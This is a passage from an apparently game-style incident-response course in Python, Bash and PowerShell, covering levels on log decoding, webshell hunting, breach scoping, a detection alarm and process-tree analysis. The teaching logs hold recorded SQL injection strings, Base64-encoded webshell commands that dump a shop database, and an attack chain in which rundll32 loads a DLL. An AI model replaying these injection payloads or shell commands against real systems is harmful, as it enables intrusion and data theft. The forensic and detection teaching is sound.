192.0.2.60 09:13:31 GET /img/old-logo.png 404 0
192.0.2.15 09:13:35 GET /books/4.html 404 0
192.0.2.60 09:13:41 GET /img/old-logo.png 404 0
192.0.2.15 09:13:45 GET /books/5.html 404 0
192.0.2.15 09:14:30 GET /book.php?id=3 200 2031
198.51.100.77 09:20:31 GET /book.php?id=7%27 500 310
198.51.100.77 09:21:40 GET /book.php?id=7%27+OR+1%3D1 200 48210
198.51.100.77 09:23:05 GET /book.php?id=7%27+UNION+SELECT+name,hash+FROM+staff 200 1930
192.0.2.40 09:24:00 GET /search.php?q=ender%27s+game 200 900
198.51.100.77 09:41:19 POST /login.php 302 0
198.51.100.77 09:46:52 POST /admin/upload.php 200 64
198.51.100.77 09:48:12 GET /uploads/cover-4.gif.php?c=d2hvYW1p 200 46
198.51.100.77 09:48:40 GET /uploads/cover-4.gif.php?c=bHMgL3Zhci93d3cvc2hvcA%3D%3D 200 56
198.51.100.77 09:49:31 GET /uploads/cover-4.gif.php?c=Y2F0IC92YXIvd3d3L3Nob3AvY29uZmlnLnBocA%3D%3D 200 68
192.0.2.40 09:50:00 GET /uploads/cover-2.gif 200 800
198.51.100.77 09:55:08 GET /uploads/cover-4.gif.php?c=bXlzcWxkdW1wIHNob3AgPiB1cGxvYWRzL2Iuc3Fs 200 70
198.51.100.77 09:58:47 GET /uploads/cover-4.gif.php?c=Z3ppcCB1cGxvYWRzL2Iuc3Fs 200 58
198.51.100.77 10:02:33 GET /uploads/b.sql.gz 200 1893400
```

```file evidence/scanners.txt case=other
203.0.113.8 9
```

```file access.log case=other
203.0.113.80 08:00:00 GET /book.php?id=1%27+OR+1%3D1 200 10
203.0.113.8 08:00:01 GET /book.php?id=1%27--+ok 200 10
203.0.113.8 08:00:02 GET /book.php?id=1%22 200 10
203.0.113.8 08:00:03 GET /book.php?id=2'+OR+2%3E1 200 10
203.0.113.8 08:00:04 GET /book.php?id=3%27 403 10
```

## starter

```python starter
from urllib.parse import unquote_plus

with open("evidence/scanners.txt") as f:
    scanners = {line.split()[0] for line in f}

print(unquote_plus("fish+%26+chips"))   # try it, then remove this line
```

```bash starter
#!/bin/bash
decode() {
  local text=${1//+/ }            # + becomes a space
  printf '%b' "${text//%/\\x}"    # %27 becomes \x27, which printf turns into '
}

decode 'fish+%26+chips'; echo     # try it, then remove this line
```

```powershell starter
$scanners = Get-Content evidence/scanners.txt | ForEach-Object { ($_ -split " ")[0] }

[uri]::UnescapeDataString("fish+%26+chips".Replace("+", " "))   # try it, then remove this line
```

## solution

```python solution
from urllib.parse import unquote_plus

with open("evidence/scanners.txt") as f:
    scanners = {line.split()[0] for line in f}

with open("access.log") as f:
    for line in f:
        address, time, method, path, status, size = line.split()
        path = unquote_plus(path)
        if address in scanners and status == "200" and "'" in path:
            print(time, address, path)
```

```bash solution
#!/bin/bash
decode() {
  local text=${1//+/ }
  printf '%b' "${text//%/\\x}"
}

declare -A scanner
while read -r address _; do
  scanner[$address]=1
done < evidence/scanners.txt

while read -r address time _ path status _; do
  [[ -n ${scanner[$address]} && $status == 200 ]] || continue
  path=$(decode "$path")
  if [[ $path == *"'"* ]]; then
    echo "$time $address $path"
  fi
done < access.log
```

```powershell solution
$scanners = Get-Content evidence/scanners.txt | ForEach-Object { ($_ -split " ")[0] }

foreach ($line in Get-Content access.log) {
    $address, $time, $method, $path, $status, $size = $line -split " "
    $path = [uri]::UnescapeDataString($path.Replace("+", " "))
    if ($scanners -contains $address -and $status -eq "200" -and $path.Contains("'")) {
        "$time $address $path"
    }
}
```

## hints

- The starter shows how to decode. Turn `+` into a space first, then deal with the `%` codes.
- Look for the quote **after** decoding, or you will miss `%27`.
- Compare whole addresses. `203.0.113.80` is not `203.0.113.8`.

## debrief

First came a `500`, when a lone quote broke the page. Then two `200`s, and the second asks for staff names and password hashes. The customer searching for "ender's game" used a quote too, which is why the scanner list matters.

## check

- case main: this morning's web log
- case other: a different attacker

@@@ level iv-09
title: Not a book cover
lang: any
act: 2
carry: evidence/webshell.txt
finding: The attacker logged in as staff and uploaded a hidden page to the pictures folder.
concepts: webshells, searching files
read: bash-grep, python-files, ps-select-string

## brief

**11:45.** With a stolen password, the attacker signed in at 09:41 and uploaded something. The shop has copied its `uploads/` folder for you, with anything harmful removed.

A picture should never contain code. Find every file there that contains `<?php`, in any mix of capitals and whatever the file is called.

For each, in name order, print the name, the time of the first `200` request for it in `access.log`, and how many there were. If there were none, print `never 0`.

A request may have a query after the name: `/uploads/x.php?a=1` is a request for `x.php`.

## files

```file access.log
192.0.2.40 09:05:11 GET / 200 5120
192.0.2.40 09:05:20 GET /book.php?id=7 200 2048
192.0.2.60 09:08:02 GET /img/old-logo.png 404 0
198.51.100.77 09:12:01 GET /admin.php 404 0
198.51.100.77 09:12:02 GET /backup.zip 404 0
198.51.100.77 09:12:03 GET /.env 404 0
198.51.100.77 09:12:04 GET /phpmyadmin/ 404 0
198.51.100.77 09:12:05 GET /admin.php 404 0
198.51.100.77 09:12:06 GET /old/ 404 0
198.51.100.77 09:12:07 GET /.git/config 404 0
198.51.100.77 09:12:08 GET /test/ 404 0
192.0.2.60 09:13:01 GET /img/old-logo.png 404 0
192.0.2.15 09:13:05 GET /books/1.html 404 0
192.0.2.60 09:13:11 GET /img/old-logo.png 404 0
192.0.2.15 09:13:15 GET /books/2.html 404 0
192.0.2.60 09:13:21 GET /img/old-logo.png 404 0
192.0.2.15 09:13:25 GET /books/3.html 404 0
192.0.2.60 09:13:31 GET /img/old-logo.png 404 0
192.0.2.15 09:13:35 GET /books/4.html 404 0
192.0.2.60 09:13:41 GET /img/old-logo.png 404 0
192.0.2.15 09:13:45 GET /books/5.html 404 0
192.0.2.15 09:14:30 GET /book.php?id=3 200 2031
198.51.100.77 09:20:31 GET /book.php?id=7%27 500 310
198.51.100.77 09:21:40 GET /book.php?id=7%27+OR+1%3D1 200 48210
198.51.100.77 09:23:05 GET /book.php?id=7%27+UNION+SELECT+name,hash+FROM+staff 200 1930
192.0.2.40 09:24:00 GET /search.php?q=ender%27s+game 200 900
198.51.100.77 09:41:19 POST /login.php 302 0
198.51.100.77 09:46:52 POST /admin/upload.php 200 64
198.51.100.77 09:48:12 GET /uploads/cover-4.gif.php?c=d2hvYW1p 200 46
198.51.100.77 09:48:40 GET /uploads/cover-4.gif.php?c=bHMgL3Zhci93d3cvc2hvcA%3D%3D 200 56
198.51.100.77 09:49:31 GET /uploads/cover-4.gif.php?c=Y2F0IC92YXIvd3d3L3Nob3AvY29uZmlnLnBocA%3D%3D 200 68
192.0.2.40 09:50:00 GET /uploads/cover-2.gif 200 800
198.51.100.77 09:55:08 GET /uploads/cover-4.gif.php?c=bXlzcWxkdW1wIHNob3AgPiB1cGxvYWRzL2Iuc3Fs 200 70
198.51.100.77 09:58:47 GET /uploads/cover-4.gif.php?c=Z3ppcCB1cGxvYWRzL2Iuc3Fs 200 58
198.51.100.77 10:02:33 GET /uploads/b.sql.gz 200 1893400
```

```file uploads/cover-1.gif
GIF89a picture data
```

```file uploads/cover-2.gif
GIF89a picture data
```

```file uploads/cover-4.gif.php
GIF89a picture data
<?php /* training copy: the harmful part has been removed */ ?>
```

```file uploads/readme.txt
Covers go here. Do not upload php files.
```

```file uploads/avatar.png case=more
<?PHP /* training copy */ ?>
```

```file access.log case=more
203.0.113.8 08:00:01 GET /uploads/cover-4.gif.php 404 0
203.0.113.8 08:00:05 POST /uploads/cover-4.gif.php?x=1 200 12
203.0.113.8 08:00:06 GET /uploads/cover-4.gif.php.bak 200 12
203.0.113.8 08:00:09 GET /uploads/cover-4.gif.php 200 12
203.0.113.8 08:00:10 GET /img/avatar.png 200 12
```

## starter

```python starter
import os

for name in sorted(os.listdir("uploads")):
    with open(os.path.join("uploads", name)) as f:
        text = f.read()
```

```bash starter
#!/bin/bash
for file in uploads/*; do
  name=${file##*/}
done
```

```powershell starter
foreach ($file in Get-ChildItem uploads -File | Sort-Object Name) {
    $text = Get-Content $file.FullName -Raw
}
```

## solution

```python solution
import os

with open("access.log") as f:
    requests = [line.split() for line in f]

for name in sorted(os.listdir("uploads")):
    with open(os.path.join("uploads", name)) as f:
        if "<?php" not in f.read().lower():
            continue
    times = [r[1] for r in requests if r[3].split("?")[0] == "/uploads/" + name and r[4] == "200"]
    print(name, times[0] if times else "never", len(times))
```

```bash solution
#!/bin/bash
for file in uploads/*; do
  grep -qi '<?php' "$file" || continue
  name=${file##*/}
  first=never
  count=0
  while read -r _ time _ path status _; do
    [[ ${path%%\?*} == "/uploads/$name" && $status == 200 ]] || continue
    ((count == 0)) && first=$time
    count=$((count + 1))
  done < access.log
  echo "$name $first $count"
done
```

```powershell solution
$requests = Get-Content access.log

foreach ($file in Get-ChildItem uploads -File | Sort-Object Name) {
    $text = Get-Content $file.FullName -Raw
    if (-not $text.ToLower().Contains("<?php")) { continue }

    $first = "never"
    $count = 0
    foreach ($line in $requests) {
        $address, $time, $method, $path, $status, $size = $line -split " "
        if (($path -split "\?")[0] -ne "/uploads/$($file.Name)" -or $status -ne "200") { continue }
        if ($count -eq 0) { $first = $time }
        $count++
    }
    "$($file.Name) $first $count"
}
```

## hints

- Look inside the files and ignore their names. `GIF89a` at the start only makes a file look like a picture.
- Turn the text to lower case before you search, or use a search that ignores case.
- Cut the path at the first `?`, then compare the whole path.

## debrief

This is a webshell: a page that runs whatever its visitor sends. The fix has two parts. Check what a file really is, and never let the uploads folder run code.

## check

- case main: the shop's uploads folder
- case more: a second file, and requests that nearly match

@@@ level iv-10
title: What did they type?
lang: any
act: 2
carry: evidence/commands.txt
finding: The attacker read the database password and copied the whole database.
concepts: decoding, Base64, query strings
read: python-encoding, bash-encoding, ps-encoding

## brief

**12:10.** Every command sent to the webshell is still in the log. Each request looks like this:

```text
/uploads/NAME?c=d2hvYW1p
```

The part after `c=` is the command in Base64. An `=` at the end was written as `%3D`.

For each request to a file listed in `evidence/webshell.txt` that has a `c=` part, print `time command`, in log order. Read the commands. Do not run them.

## files

```file access.log
192.0.2.40 09:05:11 GET / 200 5120
192.0.2.40 09:05:20 GET /book.php?id=7 200 2048
192.0.2.60 09:08:02 GET /img/old-logo.png 404 0
198.51.100.77 09:12:01 GET /admin.php 404 0
198.51.100.77 09:12:02 GET /backup.zip 404 0
198.51.100.77 09:12:03 GET /.env 404 0
198.51.100.77 09:12:04 GET /phpmyadmin/ 404 0
198.51.100.77 09:12:05 GET /admin.php 404 0
198.51.100.77 09:12:06 GET /old/ 404 0
198.51.100.77 09:12:07 GET /.git/config 404 0
198.51.100.77 09:12:08 GET /test/ 404 0
192.0.2.60 09:13:01 GET /img/old-logo.png 404 0
192.0.2.15 09:13:05 GET /books/1.html 404 0
192.0.2.60 09:13:11 GET /img/old-logo.png 404 0
192.0.2.15 09:13:15 GET /books/2.html 404 0
192.0.2.60 09:13:21 GET /img/old-logo.png 404 0
192.0.2.15 09:13:25 GET /books/3.html 404 0
192.0.2.60 09:13:31 GET /img/old-logo.png 404 0
192.0.2.15 09:13:35 GET /books/4.html 404 0
192.0.2.60 09:13:41 GET /img/old-logo.png 404 0
192.0.2.15 09:13:45 GET /books/5.html 404 0
192.0.2.15 09:14:30 GET /book.php?id=3 200 2031
198.51.100.77 09:20:31 GET /book.php?id=7%27 500 310
198.51.100.77 09:21:40 GET /book.php?id=7%27+OR+1%3D1 200 48210
198.51.100.77 09:23:05 GET /book.php?id=7%27+UNION+SELECT+name,hash+FROM+staff 200 1930
192.0.2.40 09:24:00 GET /search.php?q=ender%27s+game 200 900
198.51.100.77 09:41:19 POST /login.php 302 0
198.51.100.77 09:46:52 POST /admin/upload.php 200 64
198.51.100.77 09:48:12 GET /uploads/cover-4.gif.php?c=d2hvYW1p 200 46
198.51.100.77 09:48:40 GET /uploads/cover-4.gif.php?c=bHMgL3Zhci93d3cvc2hvcA%3D%3D 200 56
198.51.100.77 09:49:31 GET /uploads/cover-4.gif.php?c=Y2F0IC92YXIvd3d3L3Nob3AvY29uZmlnLnBocA%3D%3D 200 68
192.0.2.40 09:50:00 GET /uploads/cover-2.gif 200 800
198.51.100.77 09:55:08 GET /uploads/cover-4.gif.php?c=bXlzcWxkdW1wIHNob3AgPiB1cGxvYWRzL2Iuc3Fs 200 70
198.51.100.77 09:58:47 GET /uploads/cover-4.gif.php?c=Z3ppcCB1cGxvYWRzL2Iuc3Fs 200 58
198.51.100.77 10:02:33 GET /uploads/b.sql.gz 200 1893400
```

```file evidence/webshell.txt case=two
a.php 08:00:01 2
b.php 08:00:05 1
```

```file access.log case=two
203.0.113.8 08:00:01 GET /uploads/a.php?c=dXB0aW1l 200 10
203.0.113.8 08:00:02 GET /uploads/c.php?c=dXB0aW1l 200 10
203.0.113.8 08:00:03 GET /uploads/a.php 200 10
203.0.113.8 08:00:05 GET /uploads/b.php?c=bHMgLWxh 200 10
```

## starter

```python starter
import base64

print(base64.b64decode("d2hvYW1p").decode())   # try it, then remove this line
```

```bash starter
#!/bin/bash
echo 'd2hvYW1p' | base64 -d; echo   # try it, then remove this line
```

```powershell starter
$bytes = [Convert]::FromBase64String("d2hvYW1p")
[System.Text.Encoding]::UTF8.GetString($bytes)   # try it, then remove these lines
```

## solution

```python solution
import base64

with open("evidence/webshell.txt") as f:
    shells = {"/uploads/" + line.split()[0] for line in f}

with open("access.log") as f:
    for line in f:
        address, time, method, path, status, size = line.split()
        page, mark, value = path.partition("?c=")
        if page in shells and mark:
            print(time, base64.b64decode(value.replace("%3D", "=")).decode())
```

```bash solution
#!/bin/bash
declare -A shell
while read -r name _; do
  shell["/uploads/$name"]=1
done < evidence/webshell.txt

while read -r _ time _ path _; do
  [[ $path == *"?c="* ]] || continue
  page=${path%%\?*}
  value=${path#*\?c=}
  [[ -n ${shell[$page]} ]] || continue
  echo "$time $(echo "${value//%3D/=}" | base64 -d)"
done < access.log
```

```powershell solution
$shells = Get-Content evidence/webshell.txt | ForEach-Object { "/uploads/" + ($_ -split " ")[0] }

foreach ($line in Get-Content access.log) {
    $address, $time, $method, $path, $status, $size = $line -split " "
    $page, $value = $path -split "\?c=", 2
    if ($shells -notcontains $page -or -not $value) { continue }
    $bytes = [Convert]::FromBase64String($value.Replace("%3D", "="))
    "$time $([System.Text.Encoding]::UTF8.GetString($bytes))"
}
```

## hints

- Split each path at `?c=`. The left side is the page and the right side is the command.
- Turn `%3D` back into `=` before you decode.
- Compare the page with `/uploads/` plus each name in the evidence file.

## debrief

Read as a list, it tells a story: who am I, what is here, where is the password, copy everything, pack it up. The log also shows `b.sql.gz` being downloaded at 10:02. That is the moment a break-in became a data breach.

## check

- case main: this morning's web log
- case two: two webshells, and a page that is not on the list

@@@ level iv-11
title: Whose data?
lang: any
act: 2
carry: evidence/exposed.txt
finding: Six customers in three countries were exposed, most with weak password hashes.
concepts: parsing, removing repeats, password hashes
read: python-hashing, bash-sed, ps-regex

## brief

**13:30.** By law, the shop may have to tell its customers and a regulator. It needs to know who was affected. Here is the customer part of the stolen file, `dump.sql`.

Each customer is one line: number, email, password hash and country. An email may appear twice, sometimes in different capitals. Count each person once, using their **first** line.

Print:

1. `customers: N`
2. `weak hashes: N`, counting hashes of exactly 32 hex digits. That is MD5, which can be guessed very quickly.
3. Each country and its number of customers, highest first, then by country code

## files

```file dump.sql
-- shop backup
INSERT INTO staff VALUES (1,'owner@shop.example','$2b$12$invented.hash.for.this.game.only.not.a.real.one','GB');
INSERT INTO customers VALUES (1,'ana@one.example','74d6db0dad47eef774c78b5b01a7e2d7','IE');
INSERT INTO customers VALUES (2,'ben@two.example','b84628a9657408d76a584d2c7a58aa61','GB');
INSERT INTO customers VALUES (3,'cat@one.example','$2b$12$invented.hash.for.this.game.only.not.a.real.one','GB');
INSERT INTO customers VALUES (4,'Ana@One.Example','$2b$12$invented.hash.for.this.game.only.not.a.real.one','GB');
INSERT INTO customers VALUES (5,'dev@three.example','70ff7087682d68c27137d8dd68e12c41','FR');
INSERT INTO customers VALUES (6,'eve@two.example','cfe6b544d986fd66ac61a78ee5fce1c7','GB');
INSERT INTO customers VALUES (7,'ben@two.example','b84628a9657408d76a584d2c7a58aa61','GB');
INSERT INTO customers VALUES (8,'fay@four.example','$2b$12$invented.hash.for.this.game.only.not.a.real.one','IE');
-- end
```

```file dump.sql case=ties
INSERT INTO customers VALUES (1,'a@one.example','$2b$12$invented.hash.for.this.game.only.not.a.real.one','NL');
INSERT INTO customers VALUES (2,'b@one.example','74d6db0dad47eef774c78b5b01a7e2d7','DE');
INSERT INTO customers VALUES (3,'B@one.example','b84628a9657408d76a584d2c7a58aa61','DE');
INSERT INTO customers VALUES (4,'c@one.example','74d6db0dad47eef774c78b5b01a7e2d700','ES');
INSERT INTO customers VALUES (5,'d@one.example','70ff7087682d68c27137d8dd68e12c41','ES');
```

## starter

```python starter
import re

with open("dump.sql") as f:
    for line in f:
        if line.startswith("INSERT INTO customers"):
            email, password, country = re.findall(r"'([^']*)'", line)
```

```bash starter
#!/bin/bash
# Splitting on quotes puts the email in $2, the hash in $4 and the country in $6.
awk -F"'" '/^INSERT INTO customers/ { }' dump.sql
```

```powershell starter
foreach ($line in Get-Content dump.sql) {
    if ($line -match "^INSERT INTO customers .*'([^']*)','([^']*)','([^']*)'") {
        $email, $hash, $country = $Matches[1], $Matches[2], $Matches[3]
    }
}
```

## solution

```python solution
import re
from collections import Counter

seen = set()
weak = 0
countries = Counter()

with open("dump.sql") as f:
    for line in f:
        if not line.startswith("INSERT INTO customers"):
            continue
        email, password, country = re.findall(r"'([^']*)'", line)
        if email.lower() in seen:
            continue
        seen.add(email.lower())
        weak += bool(re.fullmatch(r"[0-9a-f]{32}", password))
        countries[country] += 1

print("customers:", len(seen))
print("weak hashes:", weak)
for country, count in sorted(countries.items(), key=lambda item: (-item[1], item[0])):
    print(country, count)
```

```bash solution
#!/bin/bash
declare -A seen countries
weak=0

while IFS="'" read -r start email _ hash _ country _; do
  [[ $start == "INSERT INTO customers"* ]] || continue
  [[ -n ${seen[${email,,}]} ]] && continue
  seen[${email,,}]=1
  [[ $hash =~ ^[0-9a-f]{32}$ ]] && weak=$((weak + 1))
  countries[$country]=$((${countries[$country]:-0} + 1))
done < dump.sql

echo "customers: ${#seen[@]}"
echo "weak hashes: $weak"
for country in "${!countries[@]}"; do
  echo "$country ${countries[$country]}"
done | sort -k2,2nr -k1,1
```

```powershell solution
$seen = @{}
$weak = 0
$countries = @{}

foreach ($line in Get-Content dump.sql) {
    if ($line -notmatch "^INSERT INTO customers .*'([^']*)','([^']*)','([^']*)'") { continue }
    $email, $hash, $country = $Matches[1], $Matches[2], $Matches[3]
    if ($seen.ContainsKey($email)) { continue }
    $seen[$email] = $true
    if ($hash -match "^[0-9a-f]{32}$") { $weak++ }
    $countries[$country] += 1
}

"customers: $($seen.Count)"
"weak hashes: $weak"
$countries.GetEnumerator() |
    Sort-Object @{ Expression = "Value"; Descending = $true }, Name |
    ForEach-Object { "$($_.Name) $($_.Value)" }
```

## hints

- The starter pulls out the three values. Staff are in a different table, so leave them out.
- Keep a set of emails in lower case, and skip a line if its email is already there.
- For weak hashes, the whole value must be 32 hex digits, no more and no less.

## debrief

The long hashes that start with `$2b$` are bcrypt, which is slow to guess on purpose. The shop had moved to it but never upgraded its older accounts. Those customers need to change that password everywhere they used it.

## check

- case main: the stolen file
- case ties: a tie, and a hash that is too long

@@@ level iv-12
title: Never again
lang: any
act: 2
difficulty: boss
finding: Case closed.
concepts: detection, everything from the case
read: malware-rules, python-regex, bash-arrays, ps-regex

## brief

**Tuesday, 09:00.** The shop has fixed the book page, reset its passwords and removed the webshell. It has one last request: "Next time, can we know **before** the spam starts?"

Write the alarm. Go through `today.log` and look for three signs from each address:

- `scan`: 404s for at least 5 different paths
- `inject`: a decoded path with a `'`, and somewhere after it a space, then `or`, `union` or `select` in any capitals, then another space
- `shell`: a `200` for a path that starts with `/uploads/` and ends with `.php`, not counting the query

For each address with at least one sign, in order of first appearance, print it with its signs in the order above. Add `(seen before)` if the address is in `evidence/injections.txt`. Finish with the number of alerts:

```text
203.0.113.1: scan, shell (seen before)
alerts: 1
```

## files

```file today.log
192.0.2.40 08:01:10 GET / 200 5120
203.0.113.9 08:03:00 GET /login 404 0
203.0.113.9 08:03:01 GET /test.php 404 0
203.0.113.9 08:03:02 GET /db.sql 404 0
192.0.2.40 08:03:30 GET /search.php?q=ender%27s+game 200 900
203.0.113.9 08:04:01 GET /api/ 404 0
203.0.113.9 08:04:02 GET /old.zip 404 0
198.51.100.77 08:05:12 GET /book.php?id=7%27+OR+1%3D1 400 120
203.0.113.9 08:06:40 GET /book.php?id=1%27+union+select+1 400 120
192.0.2.60 08:07:00 GET /uploads/cover-2.gif 200 800
203.0.113.24 08:09:55 GET /uploads/new.php?c=aWQ%3D 200 31
203.0.113.24 08:10:55 GET /uploads/new.php?c=aWQ%3D 200 31
198.51.100.77 08:12:00 GET /uploads/cover-4.gif.php 404 0
```

```file today.log case=near
192.0.2.1 08:00:00 GET /a 404 0
192.0.2.1 08:00:01 GET /b 404 0
192.0.2.1 08:00:02 GET /c 404 0
192.0.2.1 08:00:03 GET /d 404 0
192.0.2.1 08:00:04 GET /d 404 0
192.0.2.2 08:00:05 GET /search.php?q=black+or+white 200 10
192.0.2.3 08:00:06 GET /search.php?q=o%27connor+oral+history 200 10
192.0.2.4 08:00:07 GET /uploads/x.php 404 0
192.0.2.5 08:00:08 GET /uploads/list?file=x.php 200 10
192.0.2.6 08:00:09 GET /book.php?id=1%27+UnIoN+all 200 10
```

```file evidence/injections.txt case=full
08:00:00 203.0.113.8 /book.php?id=1' OR 1=1
```

```file today.log case=full
203.0.113.8 09:00:00 GET /uploads/a.php?c=1 200 5
203.0.113.80 09:00:01 GET /uploads/a.php 200 5
203.0.113.8 09:00:02 GET /1 404 0
203.0.113.8 09:00:03 GET /2 404 0
203.0.113.8 09:00:04 GET /3 404 0
203.0.113.8 09:00:05 GET /4 404 0
203.0.113.8 09:00:06 GET /x?q=%27a+select+b 404 0
```

## starter

```python starter
import re
from urllib.parse import unquote_plus

with open("evidence/injections.txt") as f:
    seen_before = {line.split()[1] for line in f}

with open("today.log") as f:
    for line in f:
        address, time, method, path, status, size = line.split()
```

```bash starter
#!/bin/bash
decode() {
  local text=${1//+/ }
  printf '%b' "${text//%/\\x}"
}

# evidence/injections.txt: time address path
while read -r address time method path status size; do
  :
done < today.log
```

```powershell starter
$seenBefore = Get-Content evidence/injections.txt | ForEach-Object { ($_ -split " ")[1] }

foreach ($line in Get-Content today.log) {
    $address, $time, $method, $path, $status, $size = $line -split " "
}
```

## solution

```python solution
import re
from urllib.parse import unquote_plus

with open("evidence/injections.txt") as f:
    seen_before = {line.split()[1] for line in f}

missing = {}
signs = {}

with open("today.log") as f:
    for line in f:
        address, time, method, path, status, size = line.split()
        found = signs.setdefault(address, set())

        if status == "404":
            missing.setdefault(address, set()).add(path)
            if len(missing[address]) >= 5:
                found.add("scan")
        if re.search(r"'.* (or|union|select) ", unquote_plus(path).lower()):
            found.add("inject")
        page = path.split("?")[0]
        if status == "200" and page.startswith("/uploads/") and page.endswith(".php"):
            found.add("shell")

alerts = 0
for address, found in signs.items():
    if found:
        alerts += 1
        names = ", ".join(name for name in ("scan", "inject", "shell") if name in found)
        print(f"{address}: {names}" + (" (seen before)" if address in seen_before else ""))
print("alerts:", alerts)
```

```bash solution
#!/bin/bash
decode() {
  local text=${1//+/ }
  printf '%b' "${text//%/\\x}"
}

declare -A before known missing count scan inject shell
while read -r _ address _; do
  before[$address]=1
done < evidence/injections.txt

order=()
pattern="'.* (or|union|select) "
while read -r address _ _ path status _; do
  if [[ -z ${known[$address]} ]]; then
    known[$address]=1
    order+=("$address")
  fi

  if [[ $status == 404 && -z ${missing["$address $path"]} ]]; then
    missing["$address $path"]=1
    count[$address]=$((${count[$address]:-0} + 1))
    ((${count[$address]} >= 5)) && scan[$address]="scan"
  fi
  text=$(decode "$path")
  [[ ${text,,} =~ $pattern ]] && inject[$address]="inject"
  page=${path%%\?*}
  [[ $status == 200 && $page == /uploads/*.php ]] && shell[$address]="shell"
done < today.log

alerts=0
for address in "${order[@]}"; do
  names=""
  for name in "${scan[$address]}" "${inject[$address]}" "${shell[$address]}"; do
    [[ -n $name ]] && names+="${names:+, }$name"
  done
  [[ -n $names ]] || continue
  alerts=$((alerts + 1))
  echo "$address: $names${before[$address]:+ (seen before)}"
done
echo "alerts: $alerts"
```

```powershell solution
$seenBefore = Get-Content evidence/injections.txt | ForEach-Object { ($_ -split " ")[1] }

$missing = @{}
$signs = [ordered]@{}

foreach ($line in Get-Content today.log) {
    $address, $time, $method, $path, $status, $size = $line -split " "
    if (-not $signs.Contains($address)) {
        $signs[$address] = @{}
        $missing[$address] = @{}
    }

    if ($status -eq "404") {
        $missing[$address][$path] = $true
        if ($missing[$address].Count -ge 5) { $signs[$address]["scan"] = $true }
    }
    $text = [uri]::UnescapeDataString($path.Replace("+", " "))
    if ($text -match "'.* (or|union|select) ") { $signs[$address]["inject"] = $true }
    $page = ($path -split "\?")[0]
    if ($status -eq "200" -and $page -like "/uploads/*.php") { $signs[$address]["shell"] = $true }
}

$alerts = 0
foreach ($address in $signs.Keys) {
    $names = "scan", "inject", "shell" | Where-Object { $signs[$address].ContainsKey($_) }
    if (-not $names) { continue }
    $alerts++
    $note = if ($seenBefore -contains $address) { " (seen before)" } else { "" }
    "${address}: $($names -join ', ')$note"
}
"alerts: $alerts"
```

## hints

- You have written most of this already. Bring back your code from the first three steps.
- Build up a record for each address as you read, then print everything at the end.
- For `inject`, decode first, make it lower case, then use the pattern `'.* (or|union|select) `, with a space at both ends of the word.
- To keep the order of first appearance, add each address to a list the first time you see it.

## debrief

The alarm stays quiet for the customer who likes *Ender's Game* and still catches yesterday's attacker trying again. It is also easy to dodge, so it is one layer and not the fix. The fix was a parameterised query, a slow password hash and an uploads folder that cannot run code.

## check

- case main: the first morning with the alarm on
- case near: visitors who only look suspicious
- case full: every sign, and a familiar address

@@@ level iv-13
title: Up the tree
lang: any
act: 3
carry: evidence/chain.txt
finding: A macro in an Excel attachment started rundll32 on WS-14 at 08:14:02.
concepts: process trees, PID reuse, joins
read: windows-processes, python-csv, bash-arrays, ps-csv

## brief

**Monday, 08:30.** You are tier 2. Tier 1 has escalated an EDR alert: `rundll32.exe` loading a DLL from `C:\Users\Public` on `WS-14`. Before anything else, find out what started it.

`alert.txt` names the process: `time host pid`. `edr.csv` lists every process start on the network, in time order, with its process ID (`pid`) and its parent's (`ppid`).

Windows reuses process IDs, so a `ppid` alone is not enough. A process's parent is the **latest** process with that `pid`, **on the same host**, that started **no later than** the child. Walk up from the alert until a parent cannot be found, then print the chain from the top down:

```text
08:02:11 WS-14 explorer.exe 2204
```

## files

```file alert.txt
08:14:02 WS-14 6120
```

```file edr.csv
time,host,pid,ppid,image,command
07:55:02,WS-14,5032,2204,notepad.exe,notepad.exe notes.txt
07:58:30,WS-22,4410,612,svchost.exe,svchost.exe -k netsvcs
08:01:05,WS-14,6120,5980,teams.exe,teams.exe --background
08:02:11,WS-14,2204,640,explorer.exe,explorer.exe
08:05:40,WS-14,4410,2204,outlook.exe,outlook.exe
08:09:51,WS-14,5032,4410,excel.exe,excel.exe invoice-0412.xlsm
08:12:30,WS-14,5980,5032,cmd.exe,cmd.exe /c copy upd.tmp C:\Users\Public\upd.dll
08:14:02,WS-14,6120,5980,rundll32.exe,rundll32.exe C:\Users\Public\upd.dll Start
08:15:00,WS-14,6188,6120,whoami.exe,whoami.exe /all
08:20:00,WS-22,5980,4410,chrome.exe,chrome.exe
```

```file alert.txt case=reuse
09:00:00 SRV-2 301
```

```file edr.csv case=reuse
time,host,pid,ppid,image,command
08:00:00,SRV-2,100,4,services.exe,services.exe
08:10:00,SRV-1,200,100,wrong.exe,wrong.exe
08:20:00,SRV-2,200,100,svchost.exe,svchost.exe -k dcom
08:30:00,SRV-2,300,200,old.exe,old.exe
08:40:00,SRV-2,300,200,wmiprvse.exe,wmiprvse.exe
09:00:00,SRV-2,301,300,powershell.exe,powershell.exe -nop
09:30:00,SRV-2,200,4,later.exe,later.exe
```

## starter

```python starter
import csv

with open("alert.txt") as f:
    time, host, pid = f.read().split()

with open("edr.csv", newline="") as f:
    rows = list(csv.DictReader(f))   # each row: {"time": ..., "host": ..., "pid": ..., ...}
```

```bash starter
#!/bin/bash
read -r time host pid < alert.txt

n=0
while IFS=, read -r t h p pp image command; do
  [[ $t == time ]] && continue     # skip the header
  times[n]=$t hosts[n]=$h pids[n]=$p ppids[n]=$pp images[n]=$image
  n=$((n + 1))
done < edr.csv
```

```powershell starter
$time, $hostName, $procId = (Get-Content alert.txt) -split " "
$rows = Import-Csv edr.csv   # each row has .time .host .pid .ppid .image .command
```

## solution

```python solution
import csv

with open("alert.txt") as f:
    time, host, pid = f.read().split()

with open("edr.csv", newline="") as f:
    rows = list(csv.DictReader(f))

def find(host, pid, latest):
    match = None
    for row in rows:
        if row["host"] == host and row["pid"] == pid and row["time"] <= latest:
            match = row   # rows are in time order, so the last match is the latest
    return match

chain = []
node = find(host, pid, time)
while node and node not in chain:
    chain.append(node)
    node = find(host, node["ppid"], node["time"])

for row in reversed(chain):
    print(row["time"], row["host"], row["image"], row["pid"])
```

```bash solution
#!/bin/bash
read -r time host pid < alert.txt

n=0
while IFS=, read -r t h p pp image command; do
  [[ $t == time ]] && continue
  times[n]=$t hosts[n]=$h pids[n]=$p ppids[n]=$pp images[n]=$image
  n=$((n + 1))
done < edr.csv

find() {   # sets found to the row number, or -1
  found=-1
  for ((i = 0; i < n; i++)); do
    if [[ ${hosts[i]} == "$1" && ${pids[i]} == "$2" && ! ${times[i]} > $3 ]]; then
      found=$i
    fi
  done
}

chain=()
find "$host" "$pid" "$time"
